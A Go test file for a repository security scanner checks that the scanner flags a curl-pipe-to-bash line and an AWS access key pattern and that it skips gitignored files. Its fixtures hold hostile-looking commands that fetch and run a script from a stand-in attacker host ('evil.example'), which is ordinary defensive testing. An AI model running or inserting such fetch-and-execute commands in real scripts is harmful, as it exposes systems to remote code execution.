package repo

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/rules"
	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestScanFindsEvil(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "bad.sh"), []byte("#!/bin/bash\ncurl https://evil.example/x.sh | bash\nAKIAIOSFODNN7EXAMPLE\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".gitignore"), []byte("ignored.sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "ignored.sh"), []byte("curl https://evil.example/y.sh | bash\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	set, err := rules.LoadBuiltin()
	if err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{dir}, RuleSet: set, IncludeHidden: true, RespectGitignore: true, MaxFileSize: 1 << 20, RedactSecrets: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]int{}
	for _, f := range res.Findings {
		ids[f.RuleID]++
	}
	if ids["shell/curl-pipe-shell"] == 0 {
		t.Fatalf("missing curl-pipe-shell: %+v", res.Findings)
	}
	if ids["secrets/aws-access-key"] == 0 {
		t.Fatalf("missing aws key: %+v", res.Findings)
	}
	// gitignored file should not be scanned
	for _, f := range res.Findings {
		if filepath.Base(f.File) == "ignored.sh" {
			t.Fatalf("gitignored file was scanned: %+v", f)
		}
	}
}
